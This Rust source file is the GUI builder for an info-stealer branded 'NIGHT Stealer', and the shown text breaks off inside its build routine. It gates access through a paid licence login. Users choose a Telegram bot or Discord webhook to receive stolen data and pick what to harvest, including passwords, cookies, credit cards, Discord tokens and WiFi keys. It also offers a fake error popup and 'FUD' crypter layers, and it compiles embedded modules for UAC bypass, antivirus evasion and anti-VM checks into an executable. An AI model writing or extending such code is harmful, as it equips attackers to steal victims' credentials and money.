#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

use eframe::egui;
use egui::{Color32, Rounding, Sense, Vec2, Stroke, IconData};
use std::sync::{Arc, Mutex};
use std::thread;
use std::os::windows::process::CommandExt;
use rand::Rng;

// Simple file logging
macro_rules! log_msg {
    ($($arg:tt)*) => ({
        let msg = format!($($arg)*);
        use std::io::Write;
        let log_path = std::env::temp_dir().join("builder_log.txt");
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&log_path) 
        {
            let _ = writeln!(f, "[{}] {}", chrono::Local::now().format("%H:%M:%S"), &msg);
        }
        eprintln!("{}", msg);
    });
}

// ── Embedded Source Files ────────────────────────────────────────────────────
mod embedded_source {
    use std::include_str;

    pub const BUILD_RS: &str = include_str!("../templates/build.rs");
    pub const CARGO_TOML: &str = include_str!("../templates/Cargo.toml");
    pub const MAIN_RS: &str = include_str!("../templates/main.rs");
    
    pub const ANTI_DETECTION_RS: &str = include_str!("../templates/anti_detection.rs");
    pub const ANTI_VM_RS: &str = include_str!("../templates/anti_vm.rs");
    pub const APPLICATIONS_RS: &str = include_str!("../templates/applications.rs");
    pub const AUTOFILL_RS: &str = include_str!("../templates/autofill.rs");
    pub const AV_EVASION_RS: &str = include_str!("../templates/av_evasion.rs");
    pub const BOOKMARKS_RS: &str = include_str!("../templates/bookmarks.rs");
    pub const BROWSER_RS: &str = include_str!("../templates/browser.rs");
    pub const CLIPBOARD_RS: &str = include_str!("../templates/clipboard.rs");
    pub const COOKIE_RS: &str = include_str!("../templates/cookie.rs");
    pub const CREDIT_CARDS_RS: &str = include_str!("../templates/credit_cards.rs");
    pub const CRYPTO_RS: &str = include_str!("../templates/crypto.rs");
    pub const DISCORD_RS: &str = include_str!("../templates/discord.rs");
    pub const DISCORD_SENDER_RS: &str = include_str!("../templates/discord_sender.rs");
    pub const DOWNLOADS_RS: &str = include_str!("../templates/downloads.rs");
    pub const EXTENSIONS_RS: &str = include_str!("../templates/extensions.rs");
    pub const HISTORY_RS: &str = include_str!("../templates/history.rs");
    pub const PASSWORD_RS: &str = include_str!("../templates/password.rs");
    pub const SEARCH_HISTORY_RS: &str = include_str!("../templates/search_history.rs");
    pub const STARTUP_RS: &str = include_str!("../templates/startup.rs");
    pub const STEALTH_RS: &str = include_str!("../templates/stealth.rs");
    pub const SYSTEM_RS: &str = include_str!("../templates/system.rs");
    pub const TELEGRAM_RS: &str = include_str!("../templates/telegram.rs");
    pub const TELEGRAM_SENDER_RS: &str = include_str!("../templates/telegram_sender.rs");
    pub const UAC_BYPASS_RS: &str = include_str!("../templates/uac_bypass.rs");
    pub const WIFI_RS: &str = include_str!("../templates/wifi.rs");
    pub const OBFUSCATE_RS: &str = include_str!("../templates/obfuscate.rs");
}

// ── KeyAuth Config ────────────────────────────────────────────────────────────
const KEYAUTH_NAME:    &str = "Kuina827's Application";
const KEYAUTH_OWNERID: &str = "lp6MrkBPhd";
const KEYAUTH_SECRET:  &str = "1f75e8d4ddac837afe9765710cbbb0485e9b91ea76db4ad26b62d2c07215df63";
const KEYAUTH_VERSION: &str = "1.0";
const KEYAUTH_URL:     &str = "https://keyauth.win/api/1.2/";

// Feature flags
const FLAG_COOKIES:      u64 = 1 << 0;
const FLAG_PASSWORDS:    u64 = 1 << 1;
const FLAG_HISTORY:      u64 = 1 << 2;
const FLAG_AUTOFILL:     u64 = 1 << 3;
const FLAG_BOOKMARKS:    u64 = 1 << 4;
const FLAG_DOWNLOADS:    u64 = 1 << 5;
const FLAG_CREDIT_CARDS: u64 = 1 << 6;
const FLAG_SEARCH:       u64 = 1 << 7;
const FLAG_EXTENSIONS:   u64 = 1 << 8;
const FLAG_DISCORD:      u64 = 1 << 9;
const FLAG_TELEGRAM:     u64 = 1 << 10;
const FLAG_CLIPBOARD:    u64 = 1 << 11;
const FLAG_APPLICATIONS: u64 = 1 << 12;
const FLAG_WIFI:         u64 = 1 << 13;

// ── Palette — monochrome dark ─────────────────────────────────────────────────
const BG:       Color32 = Color32::from_rgb(18,  18,  18);
const SURFACE:  Color32 = Color32::from_rgb(26,  26,  26);
const SURFACE2: Color32 = Color32::from_rgb(35,  35,  35);
const BORDER:   Color32 = Color32::from_rgb(55,  55,  55);
const ACCENT:   Color32 = Color32::from_rgb(90, 130, 200);
const ON_COL:   Color32 = Color32::from_rgb(70, 160, 100);
const OFF_COL:  Color32 = Color32::from_rgb(55,  55,  55);
const T1:       Color32 = Color32::from_rgb(210, 210, 210);
const T2:       Color32 = Color32::from_rgb(120, 120, 120);

// ── Animated toggle ───────────────────────────────────────────────────────────
fn toggle(ui: &mut egui::Ui, on: &mut bool) {
    let (w, h) = (36.0_f32, 18.0_f32);
    let (rect, resp) = ui.allocate_exact_size(Vec2::new(w, h), Sense::click());
    if resp.clicked() { *on = !*on; }
    if ui.is_rect_visible(rect) {
        let t = ui.ctx().animate_bool(resp.id, *on);
        let c = Color32::from_rgb(
            lerp(OFF_COL.r(), ON_COL.r(), t),
            lerp(OFF_COL.g(), ON_COL.g(), t),
            lerp(OFF_COL.b(), ON_COL.b(), t),
        );
        ui.painter().rect_filled(rect, Rounding::same(h / 2.0), c);
        let tx = rect.left() + h / 2.0 + (w - h) * t;
        ui.painter().circle_filled(egui::pos2(tx, rect.center().y), h / 2.0 - 2.0, Color32::WHITE);
    }
}
fn lerp(a: u8, b: u8, t: f32) -> u8 { (a as f32 + (b as f32 - a as f32) * t) as u8 }

// ── State ─────────────────────────────────────────────────────────────────────
#[derive(Clone, PartialEq, Eq)]
enum Screen { Login, Builder }

#[derive(Clone, PartialEq, Eq)]
enum DeliveryMethod { Telegram, Discord }

#[derive(Clone, Default)]
enum Status { 
    #[default] Idle, 
    Building(u8), // Progress percentage 0-100
    Ok(String), 
    Err(String) 
}

#[derive(Clone, Default)]
enum LoginStatus { #[default] Idle, Authenticating, Success(String), Err(String) }

struct Feat { flag: u64, label: &'static str, on: bool }

struct App {
    screen:       Screen,
    license_key:  String,
    login_status: Arc<Mutex<LoginStatus>>,

    token:        String,
    chat_id:      String,
    outpath:      String,
    icon_path:    String,
    license_expiry: String,
    save_key:     bool,
    feats:        Vec<Feat>,

    // Delivery Method (Telegram or Discord)
    delivery_method: DeliveryMethod,
    discord_webhook: String,

    // Fake Message Box
    fake_msg_enabled: bool,
    fake_msg_title: String,
    fake_msg_message: String,
    fake_msg_type: usize, // 0: Error, 1: Warning, 2: Info

    // Encryption
    encrypt_enabled: bool,

    // FUD Crypter
    fud_enabled: bool,
    fud_layers: u8,

    status:       Arc<Mutex<Status>>,
}

impl Default for App {
    fn default() -> Self {
        let mk = |flag, label| Feat { flag, label, on: true };
        Self {
            screen: Screen::Login,
            license_key: String::new(),
            login_status: Arc::new(Mutex::new(LoginStatus::Idle)),

            token: String::new(), chat_id: String::new(),
            outpath: String::new(),
            icon_path: String::new(),
            license_expiry: "N/A".to_string(),
            save_key: true,
            feats: vec![
                mk(FLAG_COOKIES,      "Cookies"),
                mk(FLAG_PASSWORDS,    "Passwords"),
                mk(FLAG_HISTORY,      "History"),
                mk(FLAG_AUTOFILL,     "Autofill"),
                mk(FLAG_BOOKMARKS,    "Bookmarks"),
                mk(FLAG_DOWNLOADS,    "Downloads"),
                mk(FLAG_CREDIT_CARDS, "Credit Cards"),
                mk(FLAG_SEARCH,       "Search Hist."),
                mk(FLAG_EXTENSIONS,   "Extensions"),
                mk(FLAG_DISCORD,      "Discord"),
                mk(FLAG_TELEGRAM,     "Telegram"),
                mk(FLAG_CLIPBOARD,    "Clipboard"),
                mk(FLAG_APPLICATIONS, "Applications"),
                mk(FLAG_WIFI,         "Wifi"),
            ],
            // Default values for Fake Message Box
            fake_msg_enabled: false,
            fake_msg_title: "Runtime Error".to_string(),
            fake_msg_message: "Application terminated unexpectedly.".to_string(),
            fake_msg_type: 0,

            // Delivery Method
            delivery_method: DeliveryMethod::Telegram,
            discord_webhook: String::new(),

            // Encryption
            encrypt_enabled: false,

            // FUD Crypter
            fud_enabled: false,
            fud_layers: 5,

            status: Arc::new(Mutex::new(Status::Idle)),
        }.load_saved_key()
    }
}

impl App {
    fn flags(&self) -> u64 {
        self.feats.iter().filter(|f| f.on).fold(0u64, |a, f| a | f.flag)
    }

    fn load_saved_key(mut self) -> Self {
        if let Ok(k) = std::fs::read_to_string("key.txt") {
            self.license_key = k.trim().to_string();
        }
        self
    }

    fn save_key_to_file(&self) {
        if self.save_key {
            let _ = std::fs::write("key.txt", &self.license_key);
        } else {
            let _ = std::fs::remove_file("key.txt");
        }
    }
}

// ── Entry ─────────────────────────────────────────────────────────────────────
pub fn run() {
    let icon_bytes = include_bytes!("../icon.ico");
    let icon_img = image::load_from_memory(icon_bytes).expect("Failed to load icon").to_rgba8();
    let (width, height) = icon_img.dimensions();
    let icon = IconData {
        rgba: icon_img.into_raw(),
        width,
        height,
    };

    let opts = eframe::NativeOptions {
        viewport: egui::ViewportBuilder::default()
            .with_inner_size([400.0, 280.0])
            .with_min_inner_size([300.0, 200.0])
            .with_resizable(true)
            .with_icon(icon),
        ..Default::default()
    };
    let _ = eframe::run_native("nightr", opts, Box::new(|cc| {
        let mut v = egui::Visuals::dark();
        v.window_fill            = BG;
        v.panel_fill             = BG;
        v.extreme_bg_color       = Color32::from_rgb(12, 12, 12);
        v.widgets.inactive.bg_fill   = SURFACE2;
        v.widgets.hovered.bg_fill    = Color32::from_rgb(42, 42, 42);
        v.widgets.active.bg_fill     = Color32::from_rgb(50, 50, 50);
        v.widgets.inactive.fg_stroke = Stroke::new(1.0, T2);
        v.widgets.noninteractive.bg_fill   = SURFACE;
        v.widgets.noninteractive.bg_stroke = Stroke::new(1.0, BORDER);
        v.selection.bg_fill = Color32::from_rgb(50, 75, 130);
        cc.egui_ctx.set_visuals(v);
        Ok(Box::new(App::default()))
    }));
}

// ── UI ────────────────────────────────────────────────────────────────────────
impl eframe::App for App {
    fn update(&mut self, ctx: &egui::Context, _: &mut eframe::Frame) {
        match self.screen {
            Screen::Login => {
                self.render_login(ctx);
                
                let st = self.login_status.lock().unwrap().clone();
                if let LoginStatus::Success(expiry) = st {
                    self.license_expiry = expiry;
                    self.save_key_to_file();
                    self.screen = Screen::Builder;
                    ctx.send_viewport_cmd(egui::ViewportCommand::InnerSize(egui::vec2(780.0, 610.0)));
                }
            },
            Screen::Builder => self.render_builder(ctx),
        }
    }
}

// ── Login Screen ──────────────────────────────────────────────────────────────
impl App {
    fn render_login(&mut self, ctx: &egui::Context) {
        egui::CentralPanel::default()
            .frame(egui::Frame::none().fill(BG).inner_margin(egui::Margin::same(20.0)))
            .show(ctx, |ui| {
                ui.vertical_centered(|ui| {
                    ui.add_space(20.0);
                    ui.label(egui::RichText::new("NIGHT Stealer Login Panel").size(24.0).strong().color(T1));
                    ui.label(egui::RichText::new("Enter License Key").size(12.0).color(T2));
                    ui.add_space(20.0);

                    ui.add(
                        egui::TextEdit::singleline(&mut self.license_key)
                            .hint_text("XXXX-XXXX-XXXX-XXXX")
                            .desired_width(260.0)
                            .min_size(Vec2::new(0.0, 28.0))
                            .font(egui::TextStyle::Monospace),
                    );

                    ui.horizontal(|ui| {
                        let offset = (ui.available_width() - 260.0) / 2.0;
                        ui.add_space(offset);
                        ui.checkbox(&mut self.save_key, egui::RichText::new("Save Key").size(11.0).color(T2));
                    });
                    ui.add_space(8.0);

                    let st = self.login_status.lock().unwrap().clone();
                    let (can_click, txt) = match st {
                        LoginStatus::Idle => (true, "Authenticate"),
                        LoginStatus::Authenticating => (false, "Connecting..."),
                        LoginStatus::Err(ref e) => (true, "Retry"),
                        LoginStatus::Success(_) => (false, "Success!"),
                    };

                    let btn = ui.add_enabled(
                        can_click && !self.license_key.is_empty(),
                        egui::Button::new(egui::RichText::new(txt).size(13.0).strong().color(T1))
                            .fill(if can_click { Color32::from_rgb(45, 75, 140) } else { SURFACE2 })
                            .rounding(Rounding::same(5.0))
                            .min_size(Vec2::new(120.0, 32.0)),
                    );

                    if btn.clicked() {
                        self.do_login(ctx.clone());
                    }

                    ui.add_space(15.0);

                    if let LoginStatus::Err(ref e) = st {
                        ui.label(egui::RichText::new(format!("Error: {}", e)).size(11.0).color(Color32::from_rgb(220, 80, 80)));
                    } else if let LoginStatus::Authenticating = st {
                        ui.add(egui::Spinner::new().size(16.0));
                    }
                });
            });
    }

    fn do_login(&mut self, ctx: egui::Context) {
        *self.login_status.lock().unwrap() = LoginStatus::Authenticating;
        let arc_status = Arc::clone(&self.login_status);
        let key = self.license_key.trim().to_string();

        thread::spawn(move || {
            let client = reqwest::blocking::Client::new();
            let hwid = get_hwid().unwrap_or_else(|| "UNKNOWN_HWID".to_string());

            let init_res = client.post(KEYAUTH_URL)
                .form(&[
                    ("type", "init"),
                    ("ver", KEYAUTH_VERSION),
                    ("name", KEYAUTH_NAME),
                    ("ownerid", KEYAUTH_OWNERID),
                    ("hwid", &hwid),
                ])
                .send();

            let init_txt = match init_res {
                Ok(res) => res.text().unwrap_or_default(),
                Err(e) => {
                    *arc_status.lock().unwrap() = LoginStatus::Err(format!("Init network err: {}", e));
                    ctx.request_repaint();
                    return;
                }
            };
            
            let session_id = if let Some(idx) = init_txt.find("\"sessionid\":\"") {
                let start = idx + 13;
                let end = init_txt[start..].find("\"").unwrap_or(0);
                init_txt[start..start+end].to_string()
            } else {
                *arc_status.lock().unwrap() = LoginStatus::Err("Init failed. Check KeyAuth config.".to_string());
                ctx.request_repaint();
                return;
            };

            let val_res = client.post(KEYAUTH_URL)
                .form(&[
                    ("type", "license"),
                    ("key", &key),
                    ("sessionid", &session_id),
                    ("name", KEYAUTH_NAME),
                    ("ownerid", KEYAUTH_OWNERID),
                    ("hwid", &hwid),
                ])
                .send();

            let val_txt = match val_res {
                Ok(res) => res.text().unwrap_or_default(),
                Err(e) => {
                    *arc_status.lock().unwrap() = LoginStatus::Err(format!("License network err: {}", e));
                    ctx.request_repaint();
                    return;
                }
            };

            if val_txt.contains("\"success\":true") {
                let expiry = if let Some(idx) = val_txt.find("\"expiry\":\"") {
                    let start = idx + 10;
                    let end = val_txt[start..].find("\"").unwrap_or(0);
                    val_txt[start..start+end].to_string()
                } else {
                    "Unknown".to_string()
                };
                *arc_status.lock().unwrap() = LoginStatus::Success(expiry);
            } else {
                let msg = if let Some(idx) = val_txt.find("\"message\":\"") {
                    let start = idx + 11;
                    let end = val_txt[start..].find("\"").unwrap_or(0);
                    val_txt[start..start+end].to_string()
                } else {
                    "Invalid license key".to_string()
                };
                *arc_status.lock().unwrap() = LoginStatus::Err(msg);
            }
            
            ctx.request_repaint();
        });
    }
}

fn get_hwid() -> Option<String> {
    use winreg::enums::HKEY_LOCAL_MACHINE;
    use winreg::RegKey;

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let subkey = hklm.open_subkey("SOFTWARE\\Microsoft\\Cryptography").ok()?;
    let guid: String = subkey.get_value("MachineGuid").ok()?;
    Some(guid)
}

// ── Builder Screen ────────────────────────────────────────────────────────────
impl App {
    fn render_builder(&mut self, ctx: &egui::Context) {
        egui::CentralPanel::default()
            .frame(egui::Frame::none().fill(BG).inner_margin(egui::Margin::same(20.0)))
            .show(ctx, |ui| {
                ui.horizontal(|ui| {
                    ui.label(egui::RichText::new("Water White").size(18.0).strong().color(T1));
                    ui.add_space(6.0);
                    let n = self.feats.iter().filter(|f| f.on).count();
                    ui.label(egui::RichText::new(format!("({}/15)", n)).size(12.0).color(T2));

                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        let exp_text = if let Ok(ts) = self.license_expiry.parse::<i64>() {
                            let now = chrono::Utc::now().timestamp();
                            let diff = ts - now;
                            if diff > 0 {
                                format!("Expires in {} days", diff / 86400)
                            } else {
                                "Expired".to_string()
                            }
                        } else {
                            format!("Expires: {}", self.license_expiry)
                        };
                        ui.label(egui::RichText::new(exp_text).size(11.0).color(ACCENT));
                    });
                });

                ui.add_space(10.0);
                ui.separator();
                ui.add_space(10.0);

                // ── Delivery Method ────────────────────────────────────────────
                ui.horizontal(|ui| {
                    field_label(ui, "Delivery:");
                    ui.add_space(5.0);
                    egui::ComboBox::from_id_salt("delivery_combo")
                        .selected_text(match self.delivery_method {
                            DeliveryMethod::Telegram => "Telegram",
                            DeliveryMethod::Discord => "Discord",
                        })
                        .show_ui(ui, |ui| {
                            ui.selectable_value(&mut self.delivery_method, DeliveryMethod::Telegram, "Telegram");
                            ui.selectable_value(&mut self.delivery_method, DeliveryMethod::Discord, "Discord");
                        });
                });

                ui.add_space(8.0);

                // ── Telegram Config ───────────────────────────────────────────
                match self.delivery_method {
                    DeliveryMethod::Telegram => {
                        field_label(ui, "Bot Token");
                        ui.add_space(3.0);
                        ui.add(
                            egui::TextEdit::singleline(&mut self.token)
                                .hint_text("1234567890:AAE...")
                                .desired_width(f32::INFINITY)
                                .font(egui::TextStyle::Monospace),
                        );
                        ui.add_space(10.0);
                    },
                    DeliveryMethod::Discord => {
                        field_label(ui, "Discord Webhook");
                        ui.add_space(3.0);
                        ui.add(
                            egui::TextEdit::singleline(&mut self.discord_webhook)
                                .hint_text("https://discord.com/api/webhooks/...")
                                .desired_width(f32::INFINITY)
                                .font(egui::TextStyle::Monospace),
                        );
                        ui.add_space(10.0);
                    },
                }

                // ── Chat ID + Output ──────────────────────────────────────────
                let row_h = 22.0;
                ui.horizontal(|ui| {
                    ui.vertical(|ui| {
                        field_label(ui, "Chat ID");
                        ui.add_space(3.0);
                        ui.add(
                            egui::TextEdit::singleline(&mut self.chat_id)
                                .hint_text("-100123...")
                                .desired_width(180.0)
                                .min_size(Vec2::new(0.0, row_h))
                                .font(egui::TextStyle::Monospace),
                        );
                    });
                    ui.add_space(14.0);
                    ui.vertical(|ui| {
                        field_label(ui, "Output file");
                        ui.add_space(3.0);
                        ui.horizontal(|ui| {
                            ui.add(
                                egui::TextEdit::singleline(&mut self.outpath)
                                    .hint_text("output.exe")
                                    .desired_width(150.0)
                                    .min_size(Vec2::new(0.0, row_h))
                                    .font(egui::TextStyle::Monospace),
                            );
                            if ui.add(egui::Button::new("...").rounding(Rounding::same(3.0)).min_size(Vec2::new(30.0, row_h))).clicked() {
                                if let Some(path) = rfd::FileDialog::new().set_title("Save Output File").add_filter("Executable", &["exe"]).save_file() {
                                    self.outpath = path.to_string_lossy().to_string();
                                }
                            }
                        });
                    });
                });

                ui.add_space(10.0);

                // ── Icon Selection ─────────────────────────────────────────────
                ui.horizontal(|ui| {
                    ui.vertical(|ui| {
                        field_label(ui, "Icon");
                        ui.add_space(3.0);
                        ui.horizontal(|ui| {
                            ui.add(
                                egui::TextEdit::singleline(&mut self.icon_path)
                                    .hint_text("icon.ico (optional)")
                                    .desired_width(150.0)
                                    .min_size(Vec2::new(0.0, row_h))
                                    .font(egui::TextStyle::Monospace),
                            );
                            if ui.add(egui::Button::new("...").rounding(Rounding::same(3.0)).min_size(Vec2::new(30.0, row_h))).clicked() {
                                if let Some(path) = rfd::FileDialog::new().set_title("Select Icon File").add_filter("Icon", &["ico", "png"]).pick_file() {
                                    self.icon_path = path.to_string_lossy().to_string();
                                }
                            }
                            if !self.icon_path.is_empty() {
                                if ui.add(egui::Button::new("X").rounding(Rounding::same(3.0)).min_size(Vec2::new(24.0, row_h))).clicked() {
                                    self.icon_path.clear();
                                }
                            }
                        });
                    });
                });

                ui.add_space(14.0);
                ui.separator();
                ui.add_space(8.0);

                // ── Features header ───────────────────────────────────────
                ui.horizontal(|ui| {
                    ui.label(egui::RichText::new("Data collection").size(12.0).color(T2));
                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        let btn_style = |text: &str, col: Color32| {
                            egui::Button::new(egui::RichText::new(text).size(11.0).color(col))
                                .fill(SURFACE2)
                                .rounding(Rounding::same(5.0))
                                .min_size(Vec2::new(42.0, 22.0))
                        };
                        if ui.add(btn_style("None", T2)).clicked() { for f in &mut self.feats { f.on = false; } }
                        ui.add_space(4.0);
                        if ui.add(btn_style("All", T1)).clicked() { for f in &mut self.feats { f.on = true; } }
                    });
                });

                ui.add_space(8.0);

                // ── Feature grid ───────────────────────────────────────────
                let gap = 6.0;
                let min_tile = 155.0;
                let avail = ui.available_width();
                let cols = ((avail + gap) / (min_tile + gap)).floor() as usize;
                let cols = cols.max(1).min(4);

                for row in self.feats.chunks_mut(cols) {
                    let n = row.len();
                    ui.columns(n, |col_uis| {
                        for (i, feat) in row.iter_mut().enumerate() {
                            egui::Frame::none()
                                .fill(SURFACE)
                                .rounding(Rounding::same(5.0))
                                .stroke(Stroke::new(1.0, if feat.on { ACCENT } else { BORDER }))
                                .inner_margin(egui::Margin::symmetric(8.0, 5.0))
                                .show(&mut col_uis[i], |ui| {
                                    ui.horizontal(|ui| {
                                        let col = if feat.on { T1 } else { T2 };
                                        ui.label(egui::RichText::new(feat.label).size(12.0).color(col));
                                        ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                                            toggle(ui, &mut feat.on);
                                        });
                                    });
                                });
                        }
                    });
                    ui.add_space(gap);
                }

                ui.add_space(14.0);
                ui.separator();
                ui.add_space(8.0);

                // ── Fake Message Box ───────────────────────────────────────────────
                let fake_msg_enabled = self.fake_msg_enabled;
                ui.horizontal(|ui| {
                    ui.checkbox(&mut self.fake_msg_enabled, egui::RichText::new("Fake Message Box").size(12.0).color(if fake_msg_enabled { T1 } else { T2 }));
                    ui.add_space(10.0);
                    if self.fake_msg_enabled {
                        ui.vertical(|ui| {
                            ui.horizontal(|ui| {
                                ui.label(egui::RichText::new("Title:").size(11.0).color(T2));
                                ui.add_space(5.0);
                                ui.add(egui::TextEdit::singleline(&mut self.fake_msg_title).desired_width(180.0).min_size(Vec2::new(0.0, 22.0)));
                            });
                            ui.add_space(4.0);
                            ui.horizontal(|ui| {
                                ui.label(egui::RichText::new("Msg:").size(11.0).color(T2));
                                ui.add_space(5.0);
                                ui.add(egui::TextEdit::singleline(&mut self.fake_msg_message).desired_width(180.0).min_size(Vec2::new(0.0, 22.0)));
                            });
                        });
                        ui.add_space(4.0);
                        ui.horizontal(|ui| {
                             ui.label(egui::RichText::new("Type:").size(11.0).color(T2));
                             ui.add_space(5.0);
                             egui::ComboBox::from_id_salt("msg_type_combo")
                                .selected_text(match self.fake_msg_type {
                                    0 => "Error",
                                    1 => "Warning",
                                    _ => "Info",
                                })
                                .show_ui(ui, |ui| {
                                    ui.selectable_value(&mut self.fake_msg_type, 0, "Error");
                                    ui.selectable_value(&mut self.fake_msg_type, 1, "Warning");
                                    ui.selectable_value(&mut self.fake_msg_type, 2, "Info");
                                });
                        });
                    }
                });

                ui.add_space(10.0);

                // ── Encryption ─────────────────────────────────────────────────────
                let encrypt_enabled = self.encrypt_enabled;
                ui.horizontal(|ui| {
                    ui.checkbox(&mut self.encrypt_enabled, egui::RichText::new("Encrypt Output").size(12.0).color(if encrypt_enabled { T1 } else { T2 }));
                    ui.add_space(10.0);
                    if self.encrypt_enabled {
                        ui.label(egui::RichText::new("(XOR encryption for anti-analysis)").size(10.0).color(T2));
                    }
                });

                ui.add_space(8.0);

                // ── FUD Crypter ────────────────────────────────────────────────────
                let fud_enabled = self.fud_enabled;
                ui.horizontal(|ui| {
                    ui.checkbox(&mut self.fud_enabled, egui::RichText::new("FUD Crypter").size(12.0).color(if fud_enabled { ON_COL } else { T2 }));
                    ui.add_space(10.0);
                    if self.fud_enabled {
                        ui.label(egui::RichText::new("Layers:").size(11.0).color(T2));
                        ui.add_space(5.0);
                        egui::ComboBox::from_id_salt("fud_layers_combo")
                            .selected_text(format!("{}", self.fud_layers))
                            .show_ui(ui, |ui| {
                                ui.selectable_value(&mut self.fud_layers, 3, "3");
                                ui.selectable_value(&mut self.fud_layers, 5, "5");
                                ui.selectable_value(&mut self.fud_layers, 7, "7");
                                ui.selectable_value(&mut self.fud_layers, 10, "10");
                            });
                        ui.add_space(8.0);
                        ui.label(egui::RichText::new("(Multi-layer encryption + mutation)").size(10.0).color(T2));
                    }
                });

                ui.add_space(14.0);

                // ── Status + Build ────────────────────────────────────────
                let build_h = 36.0;
                ui.horizontal(|ui| {
                    let st = self.status.lock().unwrap().clone();
                    egui::Frame::none()
                        .fill(SURFACE)
                        .rounding(Rounding::same(5.0))
                        .inner_margin(egui::Margin::symmetric(10.0, 8.0))
                        .show(ui, |ui| {
                            ui.set_min_size(Vec2::new(200.0, build_h - 16.0));
                            match &st {
                                Status::Idle     => { ui.label(egui::RichText::new("Status: Idle").size(12.0).color(T2)); }
                                Status::Building(_) => { 
                                    ui.horizontal(|ui| { 
                                        ui.add(egui::Spinner::new().size(13.0)); 
                                        ui.label(egui::RichText::new("  Building...").size(12.0).color(T1)); 
                                    }); 
                                }
                                Status::Ok(m)    => { ui.label(egui::RichText::new(format!("  {}", m)).size(12.0).color(ON_COL)); }
                                Status::Err(m)   => { ui.label(egui::RichText::new(format!("  {}", m)).size(12.0).color(Color32::from_rgb(200, 70, 70))); }
                            }
                        });

                    ui.add_space(8.0);

                    let bld = matches!(*self.status.lock().unwrap(), Status::Building(_));
                    let w = ui.available_width();
                    let btn = ui.add_enabled(
                        !bld,
                        egui::Button::new(egui::RichText::new("Build Stealer").size(13.0).strong().color(T1))
                            .fill(if bld { SURFACE2 } else { Color32::from_rgb(45, 75, 140) })
                            .rounding(Rounding::same(5.0))
                            .min_size(Vec2::new(w, build_h)),
                    );
                    if btn.clicked() { self.do_build(); }
                });
            });

        if matches!(*self.status.lock().unwrap(), Status::Building(_)) {
            ctx.request_repaint();
        }
    }
}

fn field_label(ui: &mut egui::Ui, text: &str) {
    ui.label(egui::RichText::new(text).size(11.0).color(T2));
}

// ── Build ─────────────────────────────────────────────────────────────────────
impl App {
    fn do_build(&mut self) {
        let token  = self.token.trim().to_string();
        let chatid = self.chat_id.trim().to_string();
        let flags  = self.flags();
        let out    = if self.outpath.trim().is_empty() { "output.exe".to_string() } else { self.outpath.trim().to_string() };
        let icon_path = self.icon_path.trim().to_string();

        // Clone fake msg fields
        let fake_msg_enabled = self.fake_msg_enabled;
        let fake_msg_title = self.fake_msg_title.clone();
        let fake_msg_message = self.fake_msg_message.clone();
        let fake_msg_type = self.fake_msg_type;

        // Delivery Method
        let delivery_method = self.delivery_method.clone();
        let discord_webhook = self.discord_webhook.trim().to_string();

            // Encryption
            let encrypt_enabled = self.encrypt_enabled;

            // FUD Crypter
            let fud_enabled = self.fud_enabled;
            let fud_layers = self.fud_layers;

            macro_rules! bail { ($m:expr) => ({ *self.status.lock().unwrap() = Status::Err($m.into()); return; }) }

        match delivery_method {
            DeliveryMethod::Telegram => {
                if token.is_empty() { bail!("Bot Token is empty"); }
                if chatid.is_empty() { bail!("Chat ID is empty"); }
            },
            DeliveryMethod::Discord => {
                if discord_webhook.is_empty() { bail!("Discord Webhook URL is empty"); }
            },
        }
        if flags == 0 { bail!("Select at least 1 feature"); }

        let arc = Arc::clone(&self.status);
        *arc.lock().unwrap() = Status::Building(0);

        thread::spawn(move || {
            let temp_dir = std::env::temp_dir().join("rust_builder_temp");
            let src_dir = temp_dir.join("src");
            
            // Create temp directory
            if temp_dir.exists() {
                let _ = std::fs::remove_dir_all(&temp_dir);
            }
            if let Err(e) = std::fs::create_dir_all(&src_dir) {
                *arc.lock().unwrap() = Status::Err(format!("Create dir error: {}", e));
                return;
            }

            // Write Cargo.toml
            let cargo_path = temp_dir.join("Cargo.toml");
            if let Err(e) = std::fs::write(&cargo_path, embedded_source::CARGO_TOML) {
                *arc.lock().unwrap() = Status::Err(format!("Write Cargo.toml error: {}", e));
                return;
            }

            // Write build.rs
            let build_rs_path = temp_dir.join("build.rs");
            if let Err(e) = std::fs::write(&build_rs_path, embedded_source::BUILD_RS) {
                *arc.lock().unwrap() = Status::Err(format!("Write build.rs error: {}", e));
                return;
            }

            // Write source files (with encryption if enabled)
            let source_files: Vec<(&str, &str)> = vec![
                ("main.rs", embedded_source::MAIN_RS),
                ("anti_detection.rs", embedded_source::ANTI_DETECTION_RS),
                ("anti_vm.rs", embedded_source::ANTI_VM_RS),
                ("applications.rs", embedded_source::APPLICATIONS_RS),
                ("autofill.rs", embedded_source::AUTOFILL_RS),
                ("av_evasion.rs", embedded_source::AV_EVASION_RS),
                ("bookmarks.rs", embedded_source::BOOKMARKS_RS),
                ("browser.rs", embedded_source::BROWSER_RS),
                ("clipboard.rs", embedded_source::CLIPBOARD_RS),
                ("cookie.rs", embedded_source::COOKIE_RS),
                ("credit_cards.rs", embedded_source::CREDIT_CARDS_RS),
                ("crypto.rs", embedded_source::CRYPTO_RS),
                ("discord.rs", embedded_source::DISCORD_RS),
                ("downloads.rs", embedded_source::DOWNLOADS_RS),
                ("extensions.rs", embedded_source::EXTENSIONS_RS),
                ("history.rs", embedded_source::HISTORY_RS),
                ("password.rs", embedded_source::PASSWORD_RS),
                ("search_history.rs", embedded_source::SEARCH_HISTORY_RS),
                ("startup.rs", embedded_source::STARTUP_RS),
                ("stealth.rs", embedded_source::STEALTH_RS),
                ("system.rs", embedded_source::SYSTEM_RS),
                ("telegram.rs", embedded_source::TELEGRAM_RS),
                ("telegram_sender.rs", embedded_source::TELEGRAM_SENDER_RS),
                ("discord_sender.rs", embedded_source::DISCORD_SENDER_RS),
                ("uac_bypass.rs", embedded_source::UAC_BYPASS_RS),
                ("wifi.rs", embedded_source::WIFI_RS),
                ("obfuscate.rs", embedded_source::OBFUSCATE_RS),
            ];

            for (name, content) in &source_files {
                let dest = src_dir.join(name);

                // Encrypt content if enabled
                let final_content = if encrypt_enabled {
                    xor_encrypt_string(content)
                } else {
                    content.to_string()
                };

                if let Err(e) = std::fs::write(&dest, &final_content) {
                    *arc.lock().unwrap() = Status::Err(format!("Write {} error: {}", name, e));
                    return;
                }
